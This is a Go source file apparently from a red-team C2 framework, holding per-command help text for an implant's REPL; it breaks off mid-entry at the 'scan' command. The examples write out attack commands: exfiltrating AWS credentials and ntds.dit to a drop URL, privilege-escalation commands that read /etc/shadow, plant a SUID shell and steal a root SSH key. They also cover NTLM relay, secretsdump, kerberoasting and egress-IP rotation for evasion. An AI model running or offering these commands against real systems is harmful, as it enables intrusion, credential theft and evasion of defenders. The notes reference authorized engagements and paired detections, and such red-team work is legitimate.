package main

import (
	"fmt"
	"strings"
	"unicode/utf8"

	"internal/sync-mesh/pkg/tui"
)

// ────────────────────────────────────────────────────────────────────────────
// Per-command CLI help (`<cmd> -h`, `<cmd> --help`, `help <cmd>`)
//
// The REPL forwards unknown commands to the selected peer, so a bare `-h` on a
// passthrough command (ls, cat, ps, …) is a legitimate REMOTE argument and must
// NOT be intercepted. We therefore only render help for commands that have an
// explicit entry here — local commands with a real parameter surface.
//
// Mandatory parameters are called out two ways so they are unmistakable:
//   • the synopsis uses <angle> = required, [square] = optional
//   • required params are listed in their own "Required:" section
// The same required/optional split is mirrored in the web ⌘ Commands menu
// (static/graph.gohtml, static/filebrowser.gohtml): args without `optional:true`
// now render a "required" badge. Keep the two surfaces in sync.
// ────────────────────────────────────────────────────────────────────────────

// helpArg is one documented parameter: its display form and a short description.
type helpArg struct {
	name string
	desc string
}

// cmdHelpEntry is the CLI help for a single command.
type cmdHelpEntry struct {
	tagline  string    // one-line summary
	synopsis []string  // usage lines (already using <req>/[opt] convention)
	required []helpArg // mandatory parameters
	optional []helpArg // optional parameters / flags
	examples []string
	note     string // caveats / opsec / rest-gaps
}

// cmdHelpRegistry documents the local, flag-bearing commands. Only commands
// listed here are intercepted for `-h`; everything else keeps its normal
// behaviour (including remote passthrough).
var cmdHelpRegistry = map[string]cmdHelpEntry{
	"exfil": {
		tagline: "Out-of-band file exfiltration: the rascal PUTs an on-target file to an operator drop, mesh-independent",
		synopsis: []string{
			"exfil <drop-url> <target-file> [flags]",
		},
		required: []helpArg{
			{"<drop-url>", "http(s) endpoint the target uploads to: an egress drop-sink (T1041) or a presigned cloud-bucket PUT URL (T1567.002)"},
			{"<target-file>", "path ON THE TARGET to read + exfiltrate (the operator host is never touched)"},
		},
		optional: []helpArg{
			{"--secret <s>", "sent as the X-Egress-Auth header (the drop-sink's anti-open-relay gate); never logged"},
			{"--name <obj>", "suggested object name (X-Drop-Name); defaults to the file's base name"},
			{"--raw, --no-seal", "upload UNSEALED (default is PSK-sealed with NaCl secretbox — ⚠ raw = plaintext on the wire and at rest)"},
			{"--ua <s>", "User-Agent override (default: shared Chrome UA coupled to the uTLS JA3)"},
			{"--host <sni>", "SNI + Host header override (domain-fronting)"},
			{"--proxy <url>", "route via an upstream HTTP(S) proxy (CONNECT); the uTLS handshake still runs end-to-end"},
			{"--post", "use POST instead of PUT"},
		},
		examples: []string{
			"exfil https://drop.example.com/u /home/svc/.aws/credentials --secret $DROP_KEY",
			"exfil 'https://bkt.s3.amazonaws.com/loot?X-Amz-Signature=…' 'C:\\\\Windows\\\\NTDS\\\\ntds.dit'",
		},
		note: "Egresses from the TARGET, out of band from the mesh (useful when the mesh is down/avoided). " +
			"The body is PSK-sealed by default; open it controller-side with the engagement PSK. Works on " +
			"EVERY rascal build (pure-Go uTLS); the cross-platform httpdrop BOF is the lower-footprint variant " +
			"delivered via the armory. Presigned bucket URL = zero infrastructure (P2). sha256(plaintext) is " +
			"reported for offline integrity checking. Rest-gaps: one-shot PUT (no chunking/resume); the seal " +
			"path buffers the whole file in memory (512 MiB cap); --proxy is HTTP-CONNECT, not SOCKS.",
	},
	"dllhunt": {
		tagline: "Windows DLL-hijack hunt: find the positions, prove the writability, and ask the " +
			"real loader rather than guessing",
		synopsis: []string{
			"dllhunt [--target <path|name>] [--only <kinds>] [--lpe-only] [--json]",
			"dllhunt --verify-load [--scope <dir>[,<dir>]]",
		},
		required: []helpArg{
			{"(none)", "a bare `dllhunt` enumerates services, scheduled tasks and Run keys, parses " +
				"the imports of the binaries they point at, and reports the hijack positions"},
		},
		optional: []helpArg{
			{"--target <path|name>", "scope to one binary, directory or file name. A --target that " +
				"matches no trigger is still analysed directly, so a binary nothing starts can be " +
				"examined"},
			{"--only <kinds>", "comma-separated: phantom search-order sideload dotlocal env-path " +
				"appinit appcert ifeo knowndll-drift"},
			{"--lpe-only", "keep only positions an UNPRIVILEGED principal can write — the " +
				"configuration in which every survivor is a real escalation lead"},
			{"--verify-load", "ask the real Windows loader where it resolves each candidate. " +
				"WRITES a probe DLL transiently (see the note)"},
			{"--scope <dirs>", "directory prefixes --verify-load may write into. Default-deny once " +
				"set; an unset scope proceeds with a warning, not a refusal"},
			{"--max-findings <n>", "cap the output (default 400)"},
			{"--max-files <n>", "cap the PE parse (default 4000)"},
			{"--timeout <d>", "stop after this long (default 90s); the report says it stopped early"},
			{"--json", "machine-readable report instead of the text one"},
		},
		examples: []string{
			"dllhunt",
			"dllhunt --lpe-only",
			"dllhunt --target \"C:\\\\Program Files\\\\Acme\\\\acme.exe\"",
			"dllhunt --only phantom,sideload --lpe-only",
			"dllhunt --verify-load --scope C:\\\\ProgramData\\\\Acme",
		},
		note: "WRITABILITY IS ATTACKER-RELATIVE, which is the whole reason an elevated run is still " +
			"useful. Every other tool in this class asks \"can I write here\" — so running it as " +
			"administrator makes System32 and Program Files look writable and the output becomes " +
			"worthless for the one thing it is for. Here a path counts as writable only if an " +
			"UNPRIVILEGED principal (Everyone, Authenticated Users, Users, INTERACTIVE, and the " +
			"sub-admin service accounts, which are reported but ranked lower) has effective write " +
			"rights in the DACL, computed independently of the token this process holds. " +
			"KNOWNDLLS IS READ FROM THE HIVE, not assumed: a DLL this host resolves through the " +
			"KnownDLLs section can never be redirected by a file in an application directory, " +
			"however writable it is, and the delta against the standard assumption is reported " +
			"because it decides which search-order findings are real. " +
			"A STATIC-ONLY FINDING IS CAPPED below the top severity and labelled: header parsing " +
			"alone, however clean, does not present as high-confidence. Only a proof signal lifts " +
			"the cap — a loader-verified win, or a HijackLibs citation (~618 documented DLLs are " +
			"embedded; a MATCH raises confidence, a non-match means nothing at all). " +
			"⚠ --verify-load IS THE ONE THING HERE THAT WRITES. It places an inert probe DLL at the " +
			"candidate position, backs up anything already there, asks the loader to resolve the " +
			"name with LOAD_LIBRARY_AS_DATAFILE (so no DllMain runs, no imports are resolved and " +
			"nothing executes), then removes the probe and restores the original. It proves the " +
			"SEARCH ORDER and nothing more — there is deliberately NO execution confirmation, " +
			"because proving execution means planting a library in an auto-start position and " +
			"triggering a service on a live host. " +
			"REST-GAPS: no COM/manifest AutoElevate UAC-bypass discovery; no ETW runtime view, so " +
			"anything loaded later with LoadLibrary is invisible; SxS/WinSxS manifests are not " +
			"parsed, so a finding for a manifest-resolved assembly may be dead; unquoted service " +
			"paths are resolved rather than reported, because that vector plants an EXECUTABLE and " +
			"belongs in `privesc`. Windows-only — it refuses honestly elsewhere and points at " +
			"`dylibscan` (macOS) and `privesc` (Linux). " +
			"Shape adapted from DLLHijackHunter (ProjectMerai, MIT); no code reused. The HijackLibs " +
			"dataset is the HijackLibs project's, GPL-3.0, the same licence as this repository. " +
			"Paired detection: detection/sigma/dll_hijack_probe_and_plant.yml.",
	},
	"privesc": {
		tagline: "Local Linux privilege escalation: enumerate 17 check categories, then run the vectors " +
			"that were MEASURED to work",
		synopsis: []string{
			"privesc scan [--json] [--category <c>] [--max <n>]",
			"privesc exploit <id> [--cmd '<command>']",
		},
		required: []helpArg{
			{"scan | exploit", "scan is READ-ONLY (stats paths, reads /proc and a few config files, never " +
				"writes); exploit ACTS and is a separate, explicit step"},
			{"<id> (exploit)", "a finding id from `privesc scan` — e.g. sudo-find, suid-renamed-pyhelper, " +
				"docker-socket. Only findings marked `*` in the scan are runnable"},
		},
		optional: []helpArg{
			{"--json", "machine-readable report instead of the text one"},
			{"--category <c>", "restrict the scan to one category: suid capabilities sudo pkexec polkit " +
				"kernel group docker lxd nfs writable path shadow cron container"},
			{"--max <n>", "cap the number of findings shown"},
			{"--cmd '<command>'", "what to run as root (default: id). Takes the WHOLE remainder of the " +
				"line, so quoting is for your shell's benefit rather than this parser's — and one " +
				"matching pair of surrounding quotes is stripped"},
		},
		examples: []string{
			"privesc scan",
			"privesc scan --category sudo",
			"privesc exploit sudo-find --cmd 'id; head -1 /etc/shadow'",
			"privesc exploit suid-renamed-pyhelper --cmd 'cp /bin/sh /tmp/.s; chmod 4755 /tmp/.s'",
			"privesc exploit docker-socket --cmd 'cat /hostfs/root/.ssh/id_rsa'",
		},
		note: "EVERY TEMPLATE WAS RUN AGAINST THE REAL BINARY in a Debian 12 lab with a NOPASSWD rule: " +
			"53 vectors are confirmed to produce root (45 sudo, 5 SUID, 3 file-capability) out of 79 " +
			"catalogue entries, and each finding SAYS which kind of claim it is — \"the template was run " +
			"against the real binary in a lab and produced root\" or \"NOT measured: …\". That matters " +
			"because measuring found twelve broken templates in the first version, six of which ran " +
			"UNPRIVILEGED and reported a success. " +
			"The operator command travels base64-encoded (the environment does not survive sudo's " +
			"env_reset), so a command with quotes, pipes or newlines survives intact. " +
			"A renamed interpreter is identified by CONTENT, not by name: an unmatched SUID binary is " +
			"hashed against every catalogue binary on $PATH, so a 4755 copy of python3 called anything " +
			"at all is reported as critical rather than as an unremarkable unmatched file. " +
			"⚠ OPSEC / honesty: the memory-corruption CVEs (PwnKit, Baron Samedit, Dirty Pipe, Dirty " +
			"COW, Polkit, cgroup release_agent) are reported with the CVE, the affected range and the " +
			"method — NO proof-of-concept ships with this build; deliver one with `runrefl`/`xfer` if " +
			"you need it. Kernel and package version matches are LEADS, not verdicts (a distro backport " +
			"inverts a range). gawk, GNU tar, zip and setuid ruby drop privileges themselves (measured) " +
			"and carry a note instead of a template. Three interactive forms need a PSEUDO-TERMINAL, " +
			"which opens /dev/ptmx and is itself visible. The docker/podman socket route CREATES AND " +
			"REMOVES A CONTAINER: visible to `docker ps` in that window and in the daemon's event log " +
			"afterwards, and a ROOTLESS daemon does not escalate at all. Linux-only; needs the `full` " +
			"capability profile. Paired detection: detection/sigma/linux_privilege_escalation_enum.yml.",
	},
	"operator": {
		tagline: "Show/manage your operator identity: display handle, verified status, presence roster",
		synopsis: []string{
			"operator [info]",
			"operator name <handle>",
			"operator roster",
		},
		optional: []helpArg{
			{"info", "(default) show your handle, verified status, key id, node id, operators present"},
			{"name <handle>", "change your display handle at runtime and broadcast it to the roster"},
			{"roster", "list operators currently present on the mesh (verified handles marked ✓)"},
		},
		examples: []string{
			"operator",
			"op",
			"operator name red-lead",
			"operator roster",
		},
		note: "Alias: `op`. The handle is a free-form DISPLAY label, never a secret. " +
			"If your signing key carries a registered label (baked via `-X signing.operatorLabels`), " +
			"that VERIFIED handle is cryptographically bound to your key (M1) and wins over any " +
			"runtime `operator name` — the rename then stays local and other operators keep seeing " +
			"the verified label. Presence/handles are visible to any PSK holder (incl. relaying " +
			"rascals); only chat CONTENT is operator-sealed. Requires the daemon's operator-chat " +
			"plane (pkg/opchat); on a build without it, `operator` shows just handle + node id.",
	},
	"egress": {
		tagline: "Operator-side egress-IP rotator (fireprox/tmt-style) over AWS/GCP/Azure serverless + local rotating MITM proxy",
		synopsis: []string{
			"egress deploy --provider aws|gcp|azure --backend jump-host|proxy-per-region --regions r1,r2 [--image REF] [--target URL] [--prefix P]",
			"egress up [--listen 127.0.0.1:8080] [--policy roundrobin|random|sticky]  ·  egress down  ·  egress list  ·  egress ca [--out path]",
			"egress destroy --provider aws|gcp|azure [--all | <id>...]  ·  egress gaps",
		},
		required: []helpArg{
			{"deploy|up|down|list|destroy|ca|gaps", "subcommand"},
			{"--provider aws|gcp|azure", "target attack-cloud (deploy/destroy)"},
			{"--backend …", "jump-host (generic, header-routed) or proxy-per-region (baked target) (deploy)"},
			{"--regions r1,r2", "one proxy per region (deploy)"},
		},
		optional: []helpArg{
			{"--target URL", "baked target for proxy-per-region backend"},
			{"--image REF", "container image: GCP/Azure always; AWS jump-host only (Lambda-runtime ECR ref). AWS proxy-per-region (API Gateway) needs none."},
			{"--role-arn ARN", "AWS jump-host: pre-existing Lambda exec role (else one is created per function)"},
			{"--key <sa.json|-env>", "GCP service-account key file path (or -env for $RD_GCP_KEY)"},
			{"--tenant/--client-id/--subscription", "Azure app-registration + subscription (client secret via $RD_AZURE_SECRET)"},
			{"--prefix P", "resource-name prefix (default rd-egress)"},
			{"--listen addr", "local proxy bind (default 127.0.0.1:8080)"},
			{"--policy …", "roundrobin (default) | random | sticky (per-host affinity)"},
			{"--all", "destroy every ledgered endpoint for the provider"},
			{"--out path", "write the MITM CA PEM to a file (egress ca)"},
		},
		examples: []string{
			"egress deploy --provider aws --regions us-east-1,eu-west-1 --backend proxy-per-region --target https://api.target.example   (API Gateway; no container/IAM)",
			"egress deploy --provider aws --regions us-east-1 --backend jump-host --image 123.dkr.ecr.us-east-1.amazonaws.com/egress-proxyfn:latest   (Lambda; needs the Web Adapter)",
			"egress deploy --provider gcp --regions us-central1,europe-west1 --backend jump-host --key /keys/sa.json --image us-docker.pkg.dev/p/r/egress-proxyfn:latest",
			"egress up --listen 127.0.0.1:8080 --policy random   (then: egress ca --out /tmp/egress-ca.pem)",
			"egress destroy --provider azure --all --tenant … --client-id … --subscription …",
		},
		note: "Operator-local: nothing is sent to any peer. Secrets never on argv — AWS via $RD_AWS_ACCESS_KEY_ID/$RD_AWS_SECRET_ACCESS_KEY (+opt $RD_AWS_SESSION_TOKEN), GCP --key is a file path, Azure client secret via $RD_AZURE_SECRET. " +
			"Prereqs: the jump-host backend needs a prebuilt egress-proxyfn image in your own registry (cmd/egress-proxyfn/Dockerfile); the AWS jump-host image must additionally embed the AWS Lambda Web Adapter and creates a per-function IAM role unless --role-arn is given. AWS proxy-per-region (API Gateway) needs no container, adapter or IAM. " +
			"Honest limits (`egress gaps`): cloud egress ranges are PUBLISHED (AWS ip-ranges.json / GCP cloud.json / Azure ServiceTags — blocking the whole serverless netblock defeats this); AWS API Gateway rotates ~per-request while GCP/Azure are per-region-pool + cold-start churn; provisioning logs in your own cloud audit trail (CloudTrail/Cloud Audit Logs/Activity Log); teardown relies on the local ledger. Control-plane paths are offline-tested against faked APIs; live provisioning is lab-only.",
	},
	"hash": {
		tagline: "MD5/SHA-1/SHA-256 of the running implant (no arg) or a file on the target",
		synopsis: []string{
			"hash",
			"hash <path>",
		},
		optional: []helpArg{
			{"(no args)", "hash THIS running rascal binary (self) — the IOC forms a defender would see"},
			{"<path>", "hash an arbitrary file on the target instead of the implant"},
		},
		examples: []string{
			"hash",
			"hash /usr/local/bin/rascal",
			"hash /etc/cron.d/updater",
		},
		note: "Read-only. The implant's SHA-256 already flows PASSIVELY in `info` " +
			"(SelfSHA256), which the BlueCheck inventory keys off and VirusTotal is " +
			"looked up by; this command adds the SHA-1/MD5 that AV/YARA/threat-intel " +
			"feeds use, on demand. Self-hash is the ON-DISK image: on Linux it reads " +
			"/proc/self/exe so it still works if the binary was unlinked (memfd/staging); " +
			"on other OSes a fully in-memory implant with no resolvable path yields no " +
			"self-hash. A morphed build has a DIFFERENT hash per variant — this is a " +
			"per-variant fingerprint, not a stable implant identity.",
	},
	"note": {
		tagline: "Operator journal (notepad) for the active engagement — Markdown notes + screenshots",
		synopsis: []string{
			"note",
			"note [-t <tag>]… <markdown text…>",
			"note add [-t <tag>]… <markdown text…>",
			"note edit <id> [-t <tag>]… <markdown text…>",
			"note shot <image-file> [caption…]",
		},
		optional: []helpArg{
			{"(no args)", "list the active engagement's notes (each line shows its id)"},
			{"-t <tag>", "tag the note (repeatable); consumed before the note body"},
			{"edit <id>", "rewrite an existing note's text/tags in place (id from `note` list)"},
			{"shot <image-file>", "attach a local PNG/JPEG/GIF/WEBP as a new note (validated + copied into the engagement)"},
			{"[caption…]", "caption for an attached screenshot"},
		},
		examples: []string{
			"note -t finding Dumped SAM on WEB01; creds reused on FILE02",
			"note shot ~/Desktop/loot.png share was world-readable",
			"note",
		},
		note: "Notes are authored as Markdown and stored in the ACTIVE engagement's own " +
			"journal (notes/notebook.jsonl); they flow into the report (markdown/json/html). " +
			"Requires an active engagement — set one in Settings ▸ Engagement or " +
			"`kitgen engagement use <name>`. This is DISTINCT from `notes`, which annotates a " +
			"selected peer. Secrets are defensively masked when the report is generated, but " +
			"prefer not to paste live credentials into a note.",
	},
	"cache": {
		tagline: "Per-peer ledger of BOFs this controller transferred/cached this session",
		synopsis: []string{
			"cache [peer]",
			"transfers [peer]",
		},
		optional: []helpArg{
			{"[peer]", "filter to one peer id (exact or prefix); default: all peers, or the selected peer if one is in use"},
		},
		examples: []string{
			"cache",
			"cache 12D3KooW",
		},
		note: "Operator-local view of what THIS controller sent: `cached` = pushed once via " +
			"`armory push`/`bof-preload` (run by id with no re-transfer); `resent` = ad-hoc " +
			"`bof <file>` re-sent on every call. A peer's live in-memory cache is `bof list` / " +
			"`bof-list` on that peer. Rascal binaries are delivered once (staging/memfd or SSH " +
			"lateral-deploy) and are not cached/relayed over the mesh — not tracked here. Only " +
			"confirmed pushes are ledgered; a push that times out (id returned async) is not.",
	},
	"forward": {
		tagline: "local TCP port-forward through the mesh — real RDP/WinRM/SMB with your own client",
		synopsis: []string{
			"forward start <host:port> [<exitPeer>] [--port <n>] [--chain <p1,p2>] [--padding] [--rotate <dur>] [--rotate-bytes <n>] [--backup <p1,p2>]",
			"forward stop [<port>|all]",
			"forward status",
		},
		required: []helpArg{
			{name: "<host:port>", desc: "far-side target, resolved BY THE EXIT (never locally)"},
		},
		optional: []helpArg{
			{name: "<exitPeer>", desc: "peer that makes the final connection (default: the selected peer)"},
			{name: "--port <n>|any", desc: "local listen port (default 1080 — the same default `socks` uses, so pass it if a proxy is running; `any` takes a free one and reports it)"},
			{name: "--chain <p1,p2>", desc: "multi-hop chain before the exit"},
			{name: "--backup <p1,p2>", desc: "failover exit peers"},
			{name: "--padding", desc: "traffic padding + jitter"},
			{name: "--rotate <dur>", desc: "rotate the circuit every <dur> (default 10m, and only with --backup)"},
			{name: "--rotate-bytes <n>", desc: "rotate after n bytes (default 50 MiB, and only with --backup)"},
		},
		examples: []string{
			"forward start 10.0.0.5:3389 --port 33389   # then: mstsc /v:127.0.0.1:33389",
			"forward start 10.0.0.5:3389 --port 33389   # or: xfreerdp /v:127.0.0.1:33389 /u:CORP\\admin",
			"forward start dc01.corp.local:5985         # WinRM with your own client",
			"forward status",
		},
		note: "THIS IS HOW RDP WORKS HERE. The in-browser \"screen view\" streams " +
			"screenshots and sends synthetic input; it speaks no RDP and never did. " +
			"Rather than reimplement RDP (X.224, MCS, CredSSP/NLA, bitmap codecs) badly, " +
			"this gives your own client reach: full NLA, clipboard, drive and printer " +
			"redirection, multi-monitor — real RDP, because it IS a real RDP client. " +
			"`socks` already served FreeRDP via /proxy:socks5://, but mstsc has no proxy " +
			"setting at all, which is why a plain forward exists. Not RDP-specific: WinRM, " +
			"SMB, SQL and anything else TCP work the same way. The listener is on YOUR " +
			"machine; the EXIT peer makes the final connection, so the target sees it from " +
			"there, and a hostname is resolved by the exit (no DNS leak, and the name may " +
			"mean something else on the target network). Chaining, failover, padding and " +
			"rotation are the same circuit `socks` uses — and byte accounting is live, so " +
			"`forward status` shows traffic during a session and --rotate-bytes fires " +
			"during one. (It did not: the counter used to tally only when both " +
			"directions finished, which an interactive RDP session never does, so a " +
			"byte limit silently never applied. Fixed for `socks status` too.) " +
			"SEVERAL FORWARDS MAY RUN AT ONCE, keyed by local port — `status` lists them " +
			"all and a bare `stop` with more than one running is refused rather than " +
			"guessing. That limit used to be one-at-a-time, which was right for a human " +
			"and wrong as soon as the in-console RDP viewer wanted a forward of its own.",
	},

	"socks": {
		tagline: "SOCKS5 proxy tunneled through the P2P mesh (multi-hop, padding, rotation)",
		synopsis: []string{
			"socks start <exitPeer> [--port <n>] [--chain <p1,p2,…>] [--backup <p1,…>] [--padding] [--rotate <dur>] [--rotate-bytes <n>]",
			"socks stop",
			"socks status",
		},
		required: []helpArg{
			{"<start|stop|status>", "action to perform"},
			{"<exitPeer>", "exit-node peer ID to egress through (start only) — or omit and select one first with `use <peerID>`"},
		},
		optional: []helpArg{
			{"--port <n>", "local listen port (default 1080)"},
			{"--chain <p1,p2,…>", "multi-hop circuit through the listed peers"},
			{"--backup <p1,…>", "failover exit peers"},
			{"--padding", "traffic padding + timing jitter"},
			{"--rotate <dur>", "circuit rotation interval (e.g. 10m)"},
			{"--rotate-bytes <n>", "rotate the circuit after N bytes"},
		},
		examples: []string{
			"socks start 12D3KooW… --padding --rotate 10m",
			"socks status",
		},
		note: "The proxy runs locally on the operator's rascal; metrics are memory-only.",
	},
	"nxc": {
		tagline: "Run NetExec (nxc) on the operator host, tunneled through the mesh SOCKS5 proxy",
		synopsis: []string{
			"nxc <protocol> <target> [tool args…]",
			"netexec <protocol> <target> [tool args…]",
		},
		required: []helpArg{
			{"<protocol>", "smb | ldap | winrm | ssh | mssql | ftp | rdp | wmi | nfs"},
			{"<target>", "host / CIDR / file — as NetExec expects it"},
		},
		examples: []string{
			"nxc smb 10.0.0.0/24 -u admin -H aabb…cc --shares",
			"nxc ldap dc01 -u user -p pass --kerberoasting out.txt",
		},
		note: "Needs `socks start` first (best-effort tracked; the proxy runs on the operator's local rascal). " +
			"NetExec runs on the OPERATOR host as a normal process — the only thing on the target is the rascal; " +
			"no new detection vector. NetExec speaks raw sockets and IGNORES proxy env vars, so the runner routes " +
			"it via proxychains(-ng) — install `proxychains4` (apt) / `proxychains-ng` (brew), or its traffic will " +
			"egress DIRECTLY from this host, bypassing the mesh (the runner warns if proxychains is absent; verified " +
			"in scripts/test/nxc_test.sh). Credentials passed on argv reach the child in cleartext and appear in the host " +
			"process table for its lifetime; they are best-effort redacted in this controller's audit log but not " +
			"hidden from the OS. Requires nxc/netexec in PATH.",
	},
	"gopacket": {
		tagline: "Run a gopacket/impacket-go tool on the operator host with an auto-injected -proxy flag",
		synopsis: []string{
			"gopacket <tool> [tool args…]",
			"gp <tool> [tool args…]",
		},
		required: []helpArg{
			{"<tool>", "secretsdump | getuserspns | smbclient | wmiexec | getTGT | rbcd | … (→ gopacket-<tool>)"},
		},
		examples: []string{
			"gopacket secretsdump 'corp.local/admin:pass@dc01.corp.local'",
			"gp getuserspns 'corp.local/user:pass@dc01.corp.local'",
			"gopacket smbclient 'corp.local/admin:pass@fs01'",
		},
		note: "Needs `socks start` first. `gopacket <tool>` runs the `gopacket-<tool>` binary and prepends " +
			"`-proxy socks5h://127.0.0.1:<port>` unless you already passed one. gopacket/impacket-go tools accept " +
			"-proxy natively. Same OpSec profile as nxc: operator-host process, target sees only the rascal. " +
			"Install: go install github.com/mandiant/gopacket/cmd/<tool>@latest.",
	},
	"crackmapexec": {
		tagline: "Run CrackMapExec on the operator host, tunneled through the mesh SOCKS5 proxy",
		synopsis: []string{
			"crackmapexec <protocol> <target> [tool args…]",
			"cme <protocol> <target> [tool args…]",
		},
		examples: []string{
			"cme smb 10.0.0.0/24 -u admin -H aabb…cc",
		},
		note: "Needs `socks start` first. CrackMapExec is legacy; prefer `nxc` (NetExec), its maintained successor. " +
			"Like nxc it ignores proxy env vars, so the runner routes it via proxychains (install proxychains4/-ng, " +
			"else traffic bypasses the mesh). Same OpSec/redaction caveats as nxc. Install: pipx install crackmapexec.",
	},
	"relay": {
		tagline: "In-memory NTLM relay: rogue capture front-end + SOCKS hijack (or LDAP RBCD write)",
		synopsis: []string{
			"relay capture start --listen <host:port> --target <url> [--proto http|smb] [-k] [--ldap-object <DN>] [--ldap-rbcd <SID>]",
			"relay capture start --listen <host:port> [--proto http|smb] --capture-only   (collect NetNTLMv2, no relay)",
			"relay capture stop",
			"relay socks start --listen <host:port> [--session <id>] [--mitm]",
			"relay socks stop",
			"relay krb start --listen <host:port> --action rbcd|shadowcred|esc8 [action flags]",
			"relay krb stop | relay krb result",
			"relay list | relay hashes [export] | relay status",
		},
		required: []helpArg{
			{"<subcommand>", "capture | socks | krb | list | hashes | status"},
			{"--listen <host:port>", "capture start: victim-facing addr (HTTP :80, SMB :445). socks/krb start: listener addr"},
			{"--target <url>", "capture start: real target — http[s]://host/ (HTTP relay) or ldap[s]://host (LDAP relay). Not used with --capture-only"},
		},
		optional: []helpArg{
			{"--proto http|smb", "capture: victim-facing front-end (default http; smb is what real coercion produces)"},
			{"-k", "capture: IIS/HTTP.sys kernel-mode-auth probe-first workaround"},
			{"--capture-only", "capture: rogue auth listener that COLLECTS NetNTLMv2 for offline cracking and relays nothing (no --target); `relay hashes export` yields a hashcat -m 5600 list"},
			{"--ldap-object <DN>", "ldap/krb target: target object DN (RBCD victim computer, or Shadow-Creds object)"},
			{"--ldap-rbcd <SID>", "ldap/krb rbcd: SID granted RBCD delegation to --ldap-object (omit both for a bind-only check)"},
			{"--session <id>", "socks: pick a specific captured session (default: auto-select the sole session)"},
			{"--mitm", "socks: terminate the operator's OWN browser TLS with an ephemeral CA (printed for import) so HTTPS-target browsing decrypts — a local intercept, NOT a trust bypass"},
			{"--action rbcd|shadowcred|esc8", "krb: privileged action to run on the relayed AP-REQ (Kerberos relay is one-shot)"},
			{"--ca <url>", "krb esc8: AD CS web-enrollment base, http[s]://host/certsrv"},
			{"--esc8-template <t>", "krb esc8: certificate template (default Machine)"},
			{"--esc8-subject <cn>", "krb esc8: optional CSR subject CN"},
		},
		examples: []string{
			"relay capture start --listen 0.0.0.0:80 --target http://web.corp.local/",
			"relay capture start --listen 0.0.0.0:445 --proto smb --capture-only  (then: relay hashes export)",
			"relay socks start --listen 127.0.0.1:1080 --mitm",
			"relay capture start --listen 0.0.0.0:445 --proto smb --target ldap://dc.corp.local --ldap-object 'CN=WS01,OU=…' --ldap-rbcd S-1-5-21-…-1104",
			"relay krb start --listen 127.0.0.1:8445 --action shadowcred --target ldap://dc.corp.local --ldap-object 'CN=WS01,OU=…'",
			"relay krb start --listen 127.0.0.1:8445 --action esc8 --ca http://ca.corp.local/certsrv --esc8-template Machine  (then: relay krb result)",
		},
		note: "ACTIVE attack — authorized lab/engagement only. Coercion (PetitPotam/PrinterBug/DFSCoerce) is out of scope; use `relayscan` to find targets and a coercion tool to drive victims. Rest-gaps: EPA/channel-binding defeats HTTP relay; the SMB2 front-end is SMB 2.0.2-only (no signing/SMB3) and needs the lab for Windows-interop; LDAP relay needs LDAP signing/channel-binding NOT enforced on the DC. Capture-only (--capture-only) relays NOTHING — it terminates the NTLM handshake with its own challenge and records {user,domain,challenge,NTProofStr,blob} as a NetNTLMv2 hash; `relay hashes export` emits a `hashcat -m 5600` word list. It is the right mode when EPA/signing/LDAP-CB block the relay (the response is still crackable offline) or before a target is chosen. Kerberos relay (krb): needs the Windows krbrelay capture BOF to stream an AP-REQ to --listen (forward it over the mesh with --via); the DC/CA must accept the relayed bind/enrollment (no LDAP signing/CB / no EPA); `relay krb result` prints the PKINIT material (private key stays operator-side, never logged).",
	},
	"netintel": {
		tagline: "Passive network intel from a peer's vantage: LLDP/CDP/DTP/802.1Q/802.1X/ARP/DNS, ZERO packets sent",
		synopsis: []string{
			"netintel [lldp] [cdp] [dtp] [vlan] [dot1x] [arp] [dns] [--iface <if>] [--duration <secs>] [json]",
		},
		optional: []helpArg{
			{"[collectors]", "name one or more to narrow the run; a bare invocation enables ALL of them"},
			{"lldp", "upstream switch name/port/PVID/management IP from its own advertisements"},
			{"cdp", "Cisco gear: device ID, platform, IOS banner, NATIVE VLAN, VTP domain — the facts LLDP omits, on kit that often runs CDP with LLDP off"},
			{"dtp", "trunk-negotiation state: a switch only emits DTP while it is ENABLED, and the status TLV distinguishes Desirable/Auto from Off (`switchport nonegotiate`)"},
			{"vlan", "the 802.1Q VLAN IDs observed arriving on the port (on an access port that should be none)"},
			{"dot1x", "802.1X/NAC presence, supplicant MACs and EAP identities (aliases: 8021x, nac)"},
			{"arp", "IP↔MAC host discovery from broadcast ARP — live hosts, no scan sent"},
			{"dns", "observed queries/answers + infra SRV records (_ldap._tcp / _kerberos._tcp → DCs)"},
			{"--iface <if>", "bind to one interface (default: capture on all)"},
			{"--duration <secs>", "listen window (default 35; LLDP and DTP are ~30s-periodic, so give it one interval)"},
			{"json", "machine-readable report"},
		},
		examples: []string{
			"netintel --duration 40",
			"netintel lldp cdp --iface eth0 --duration 40",
			"netintel dtp vlan --duration 40",
			"netintel dot1x",
			"netintel json",
		},
		note: "Receive-only: it opens a raw capture socket and NEVER transmits, so it adds no " +
			"on-wire footprint. Needs Linux + CAP_NET_RAW; other platforms report unsupported " +
			"rather than pretend. The L2 collectors answer FEASIBILITY only — nothing here " +
			"negotiates a trunk, hops a VLAN or bypasses NAC. A DTP \"WOULD negotiate\" line is a " +
			"reading of one switch's own advertisement in one window, blind to NAC/port-security/" +
			"VTP-mismatch; and a negative is not a clean bill (no DTP at all also reads as " +
			"not-negotiable, and 802.1X is silent on a port that authenticated before the window). " +
			"802.1Q depends on the kernel's PACKET_AUXDATA — Linux strips the tag before the socket " +
			"sees it — so if that is refused the report says so and an empty inventory means " +
			"UNKNOWN, not untagged. Paired detection is host-side: detection/sigma/passive_netintel_afpacket.yml.",
	},
	"relayscan": {
		tagline: "RelayKing-style recon: find NTLM-relay-viable targets (ACTIVE recon)",
		synopsis: []string{
			"relayscan <target…> [--http <path>] [--https] [--format md|json|csv|targets] [--threads <n>] [--timeout <sec>] [--no-smb] [--no-coercion]",
		},
		required: []helpArg{
			{"<target…>", "one or more CIDRs/hosts to scan"},
		},
		optional: []helpArg{
			{"--http <path>", "probe this HTTP path for NTLM (e.g. /ews/)"},
			{"--https", "probe over HTTPS"},
			{"--format md|json|csv|targets", "output format (default md)"},
			{"--threads <n>", "concurrent workers"},
			{"--timeout <sec>", "per-target timeout"},
			{"--no-smb", "skip SMB signing checks"},
			{"--no-coercion", "skip coercion-surface checks"},
		},
		examples: []string{
			"relayscan 10.0.0.0/24 --http /ews/ --format targets",
		},
		note: "Active recon — NOT opsec-quiet. Requires a selected peer (`use <peerID>`).",
	},
	"scan": {
		tagline: "Port scan from a peer's network position (opsec presets)",
		synopsis: []string{
			"scan <cidr> [ports] [--stealth] [--jitter <a-b>] [--shuffle] [--rand-src-port] [--syn]",
		},
